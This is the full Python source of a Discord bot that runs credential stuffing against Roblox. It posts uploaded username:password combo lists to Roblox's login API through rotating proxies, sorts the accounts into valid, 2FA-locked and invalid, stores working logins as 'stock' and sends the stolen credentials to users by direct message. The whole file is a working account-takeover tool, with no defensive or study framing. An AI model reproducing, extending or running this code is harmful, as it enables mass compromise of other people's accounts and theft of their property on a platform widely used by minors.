import discord
from discord.ext import commands
from discord.ui import Button, View, Modal, TextInput
import requests
import asyncio
import time
import os
import re
import random
from collections import defaultdict

TOKEN = os.environ.get("TOKEN", "")

VERSION = "v3.3.0"
OWNER_ID = 1098032645004333097
WHITELISTED_USERS = [1098032645004333097, 1361095751823790100]

intents = discord.Intents.default()
intents.message_content = True
bot = commands.Bot(command_prefix="!", intents=intents, help_command=None)

STOCK_FILE = "valid.txt"

# Load proxies from proxies.txt
def load_proxies():
    try:
        with open("proxies.txt", "r") as f:
            return [line.strip() for line in f if line.strip()]
    except:
        return []

PROXIES = load_proxies()
print(f"Loaded {len(PROXIES)} proxies")

cooldowns = defaultdict(dict)

def is_authorized(user_id):
    return user_id in WHITELISTED_USERS

def check_cooldown(user_id, button_type):
    now = time.time()
    if user_id in cooldowns[button_type]:
        if now - cooldowns[button_type][user_id] < 180:
            return False
    return True

def set_cooldown(user_id, button_type):
    cooldowns[button_type][user_id] = time.time()

def check_combo(username, password):
    # Pick a random proxy
    proxy = None
    if PROXIES:
        proxy = random.choice(PROXIES)
        proxies_dict = {"http": f"http://{proxy}", "https": f"http://{proxy}"}
    else:
        proxies_dict = None
    
    try:
        r = requests.post(
            "https://auth.roblox.com/v2/login",
            json={"ctype": "username", "cvalue": username, "password": password},
            headers={"User-Agent": "Mozilla/5.0"},
            timeout=10,
            proxies=proxies_dict
        )
        if r.status_code == 200:
            return "valid"
        elif r.status_code == 403:
            try:
                data = r.json()
                if "TwoFactorAuth" in str(data) or "2FA" in str(data):
                    return "locked"
            except:
                pass
            return "invalid"
        else:
            return "invalid"
    except:
        return "error"

def save_to_stock(combo):
    with open(STOCK_FILE, "a") as f:
        f.write(combo + "\n")

def read_stock():
    try:
        with open(STOCK_FILE, "r") as f:
            return [line.strip() for line in f if line.strip()]
    except:
        return []

def clear_stock():
    open(STOCK_FILE, "w").close()

def get_total_stock():
    return len(read_stock())

def parse_combo(line):
    line = line.strip()
    if not line:
        return None
    # Remove leading number and dot (e.g., "7. username:password")
    line = re.sub(r'^\d+\.\s*', '', line)
    if ':' not in line:
        return None
    username, password = line.split(':', 1)
    return (username.strip(), password.strip())

def get_roblox_user_info(username):
    try:
        r = requests.get(f"https://api.roblox.com/users/get-by-username?username={username}")
        if r.status_code == 200:
            data = r.json()
            user_id = data.get("Id")
            if user_id:
                r2 = requests.get(f"https://users.roblox.com/v1/users/{user_id}")
                if r2.status_code == 200:
                    user_data = r2.json()
                    avatar_url = f"https://www.roblox.com/headshot-thumbnail/image?userId={user_id}&width=420&height=420&format=png"
                    return {
                        "user_id": user_id,
                        "username": username,
                        "join_date": user_data.get("created", "Unknown").split("T")[0] if user_data.get("created") else "Unknown",
                        "avatar_url": avatar_url
                    }
        return None
    except:
        return None

class AccountCheckModal(Modal):
    def __init__(self):
        super().__init__(title="Account Check", timeout=120)
        self.username_input = TextInput(label="Username", placeholder="Enter Roblox username", required=True, style=discord.TextStyle.short)
        self.password_input = TextInput(label="Password", placeholder="Enter Roblox password", required=True, style=discord.TextStyle.short)
        self.add_item(self.username_input)
        self.add_item(self.password_input)
    
    async def on_submit(self, interaction: discord.Interaction):
        username = self.username_input.value.strip()
        password = self.password_input.value.strip()
        combo = f"{username}:{password}"
        
        await interaction.response.defer(ephemeral=True)
        
        user_info = get_roblox_user_info(username)
        
        confirm_embed = discord.Embed(
            title="Confirm Account Details",
            description="Please verify the account information below before checking.",
            color=0x2b2d31
        )
        
        if user_info:
            confirm_embed.set_thumbnail(url=user_info["avatar_url"])
            confirm_embed.add_field(name="Username", value=user_info["username"], inline=True)
            confirm_embed.add_field(name="User ID", value=user_info["user_id"], inline=True)
            confirm_embed.add_field(name="Join Date", value=user_info["join_date"], inline=True)
        else:
            confirm_embed.add_field(name="Username", value=username, inline=True)
        
        confirm_embed.add_field(name="Password", value="••••••••", inline=True)
        confirm_embed.set_footer(text="Click Confirm to check this account")
        
        view = ConfirmView(username, password, combo, user_info)
        await interaction.followup.send(embed=confirm_embed, view=view, ephemeral=True)

class ConfirmView(View):
    def __init__(self, username, password, combo, user_info):
        super().__init__(timeout=60)
        self.username = username
        self.password = password
        self.combo = combo
        self.user_info = user_info
    
    @discord.ui.button(label="Confirm", style=discord.ButtonStyle.green)
    async def confirm_button(self, interaction: discord.Interaction, button: Button):
        await interaction.response.edit_message(content="Checking account...", embed=None, view=None)
        
        result = check_combo(self.username, self.password)
        
        result_embed = discord.Embed(color=0x00ff00 if result == "valid" else 0xffa500 if result == "locked" else 0xff0000)
        
        if self.user_info:
            result_embed.set_thumbnail(url=self.user_info["avatar_url"])
            result_embed.add_field(name="Username", value=self.user_info["username"], inline=True)
            result_embed.add_field(name="User ID", value=self.user_info["user_id"], inline=True)
        
        if result == "valid":
            save_to_stock(self.combo)
            result_embed.title = "Account Valid"
            result_embed.description = f"Account `{self.username}` is valid and has been saved to stock."
        elif result == "locked":
            result_embed.title = "Account Locked (2FA Required)"
            result_embed.description = f"Account `{self.username}` has correct password but requires 2FA.\n\n**Note:** This account was NOT saved to stock."
        elif result == "invalid":
            result_embed.title = "Account Invalid"
            result_embed.description = f"Account `{self.username}` has wrong password or does not exist."
        else:
            result_embed.title = "Error"
            result_embed.description = f"Could not check account `{self.username}`. Try again later."
        
        result_embed.set_footer(text=f"Version {VERSION}")
        await interaction.edit_original_response(embed=result_embed, content=None)
    
    @discord.ui.button(label="Cancel", style=discord.ButtonStyle.red)
    async def cancel_button(self, interaction: discord.Interaction, button: Button):
        await interaction.response.edit_message(content="Check cancelled.", embed=None, view=None)

class AccountCheckButton(View):
    def __init__(self):
        super().__init__(timeout=60)
    
    @discord.ui.button(label="Check Account", style=discord.ButtonStyle.primary)
    async def check_button(self, interaction: discord.Interaction, button: Button):
        modal = AccountCheckModal()
        await interaction.response.send_modal(modal)

class BulkResultsView(View):
    def __init__(self, valid_accounts, locked_accounts, user_id):
        super().__init__(timeout=120)
        self.valid_accounts = valid_accounts
        self.locked_accounts = locked_accounts
        self.user_id = user_id
    
    @discord.ui.button(label="Get Valid Accounts", style=discord.ButtonStyle.green)
    async def get_valid(self, interaction: discord.Interaction, button: Button):
        if interaction.user.id != self.user_id:
            await interaction.response.send_message("These accounts are not for you. Run /bulkcheck yourself.", ephemeral=True)
            return
        
        if not check_cooldown(interaction.user.id, "valid"):
            await interaction.response.send_message("You can only get valid accounts every 3 minutes. Please wait.", ephemeral=True)
            return
        
        set_cooldown(interaction.user.id, "valid")
        
        try:
            if not self.valid_accounts:
                await interaction.response.send_message("No valid accounts!", ephemeral=True)
                return
            msg = "\n".join(self.valid_accounts)
            if len(msg) > 1900:
                msg = msg[:1900] + "\n... (truncated)"
            await interaction.user.send(f"Valid Accounts:\n{msg}")
            await interaction.response.send_message(f"Sent {len(self.valid_accounts)} valid accounts to your DMs!", ephemeral=True)
        except:
            await interaction.response.send_message("Can't DM you! Enable DMs.", ephemeral=True)
    
    @discord.ui.button(label="Get Locked Accounts", style=discord.ButtonStyle.blurple)
    async def get_locked(self, interaction: discord.Interaction, button: Button):
        if interaction.user.id != self.user_id:
            await interaction.response.send_message("These accounts are not for you. Run /bulkcheck yourself.", ephemeral=True)
            return
        
        if not check_cooldown(interaction.user.id, "locked"):
            await interaction.response.send_message("You can only get locked accounts every 3 minutes. Please wait.", ephemeral=True)
            return
        
        set_cooldown(interaction.user.id, "locked")
        
        try:
            if not self.locked_accounts:
                await interaction.response.send_message("No locked accounts!", ephemeral=True)
                return
            msg = "\n".join(self.locked_accounts)
            if len(msg) > 1900:
                msg = msg[:1900] + "\n... (truncated)"
            await interaction.user.send(f"Locked Accounts (2FA required):\n{msg}")
            await interaction.response.send_message(f"Sent {len(self.locked_accounts)} locked accounts to your DMs!", ephemeral=True)
        except:
            await interaction.response.send_message("Can't DM you! Enable DMs.", ephemeral=True)

# ========== SLASH COMMANDS ==========

@bot.tree.command(name="activitytest", description="Check if the bot is working")
async def slash_activitytest(interaction: discord.Interaction):
    embed = discord.Embed(title="Bot Status", description="Bot is online and working properly!", color=0x2b2d31)
    embed.set_footer(text=f"Version {VERSION}")
    await interaction.response.send_message(embed=embed)

@bot.tree.command(name="stock", description="Show total accounts in stock")
async def slash_stock(interaction: discord.Interaction):
    total = get_total_stock()
    embed = discord.Embed(title="Current Stock", description=f"Total accounts in stock: {total}", color=0x2b2d31)
    embed.set_footer(text=f"Version {VERSION}")
    await interaction.response.send_message(embed=embed)

@bot.tree.command(name="accountcheck", description="Open a popup form to check a single account")
async def slash_accountcheck(interaction: discord.Interaction):
    view = AccountCheckButton()
    embed = discord.Embed(title="Account Check", description="Click the button below to open the account checker form.", color=0x2b2d31)
    embed.set_footer(text=f"Version {VERSION}")
    await interaction.response.send_message(embed=embed, view=view)

@bot.tree.command(name="bulkcheck", description="Upload a .txt file to check multiple accounts")
async def slash_bulkcheck(interaction: discord.Interaction, file: discord.Attachment):
    if not file.filename.endswith('.txt'):
        await interaction.response.send_message("Please upload a .txt file.", ephemeral=True)
        return
    
    await interaction.response.defer()
    
    content = await file.read()
    text = content.decode('utf-8', errors='ignore')
    
    combos = []
    for line in text.splitlines():
        parsed = parse_combo(line)
        if parsed:
            combos.append(f"{parsed[0]}:{parsed[1]}")
    
    if not combos:
        await interaction.followup.send("No valid username:password combos found.", ephemeral=True)
        return
    
    if len(combos) > 100:
        await interaction.followup.send("Maximum 100 combos per file.", ephemeral=True)
        return
    
    total = len(combos)
    msg = await interaction.followup.send(f"0/{total} Checking accounts...")
    
    valid_accounts = []
    locked_accounts = []
    invalid_count = 0
    
    for i, combo in enumerate(combos):
        username, password = combo.split(":", 1)
        
        await msg.edit(content=f"{i+1}/{total} Checking {username}...")
        
        result = check_combo(username.strip(), password.strip())
        
        if result == "valid":
            valid_accounts.append(combo)
            save_to_stock(combo)
        elif result == "locked":
            locked_accounts.append(combo)
        else:
            invalid_count += 1
        
        await asyncio.sleep(0.3)
    
    results_text = f"Valid: {len(valid_accounts)}\nInvalid: {invalid_count}\nLocked: {len(locked_accounts)}"
    embed = discord.Embed(title="Bulk Check Complete", description=results_text, color=0x00ff00)
    embed.set_footer(text=f"Version {VERSION}")
    await msg.edit(content=None, embed=embed)
    
    if valid_accounts or locked_accounts:
        view = BulkResultsView(valid_accounts, locked_accounts, interaction.user.id)
        await interaction.followup.send("Click below to receive accounts:", view=view)

@bot.tree.command(name="removestock", description="Clear all accounts from stock (authorized only)")
async def slash_removestock(interaction: discord.Interaction):
    if not is_authorized(interaction.user.id):
        embed = discord.Embed(title="Access Denied", description="Only authorized users can use this command.", color=0xff0000)
        await interaction.response.send_message(embed=embed, ephemeral=True)
        return
    valid = read_stock()
    clear_stock()
    embed = discord.Embed(title="Stock Cleared", description=f"Removed {len(valid)} valid accounts from stock.", color=0x00ff00)
    embed.set_footer(text=f"Version {VERSION}")
    await interaction.response.send_message(embed=embed)

@bot.tree.command(name="purge", description="Delete messages in channel (authorized only)")
async def slash_purge(interaction: discord.Interaction, amount: int):
    if not is_authorized(interaction.user.id):
        embed = discord.Embed(title="Access Denied", description="Only authorized users can use this command.", color=0xff0000)
        await interaction.response.send_message(embed=embed, ephemeral=True)
        return
    
    if amount < 1 or amount > 500:
        embed = discord.Embed(title="Invalid Amount", description="Amount must be between 1 and 500.", color=0xff0000)
        await interaction.response.send_message(embed=embed, ephemeral=True)
        return
    
    await interaction.response.defer(ephemeral=True)
    deleted = await interaction.channel.purge(limit=amount)
    await interaction.followup.send(f"Deleted {len(deleted)} message(s).", ephemeral=True)

@bot.tree.command(name="changelog", description="Show bot update history")
async def slash_changelog(interaction: discord.Interaction):
    embed = discord.Embed(
        title="Changelog",
        description=f"Version {VERSION}\n\nWhat's New:\n- Added proxy rotation (714 proxies loaded)\n- Fixed parser for combos like 7. username:password\n- /bulkcheck uses Discord's native file picker\n- Progress shows each username being checked\n- Whitelist for authorized users",
        color=0x2b2d31
    )
    embed.set_footer(text=f"Current Version: {VERSION}")
    await interaction.response.send_message(embed=embed)

@bot.tree.command(name="help", description="Show all available commands")
async def slash_help(interaction: discord.Interaction):
    embed = discord.Embed(
        title="Commands",
        description="Here's what I can do:",
        color=0x2b2d31
    )
    embed.add_field(name="/bulkcheck", value="Upload a .txt file, checks every account", inline=False)
    embed.add_field(name="/accountcheck", value="Check a single account", inline=False)
    embed.add_field(name="/stock", value="Shows how many accounts are saved", inline=False)
    embed.add_field(name="/removestock", value="Clears all saved accounts (owner only)", inline=False)
    embed.add_field(name="/purge", value="Deletes messages (owner only)", inline=False)
    embed.add_field(name="/changelog", value="What changed in this version", inline=False)
    embed.add_field(name="/help", value="This menu", inline=False)
    embed.set_footer(text="Format for bulkcheck: username:password (one per line)")
    await interaction.response.send_message(embed=embed)

@bot.event
async def on_ready():
    print(f"Bot online: {bot.user}")
    print(f"Version: {VERSION}")
    print(f"Authorized users: {WHITELISTED_USERS}")
    print(f"Proxies loaded: {len(PROXIES)}")
    await bot.tree.sync()
    print("Slash commands synced!")

bot.run(TOKEN)
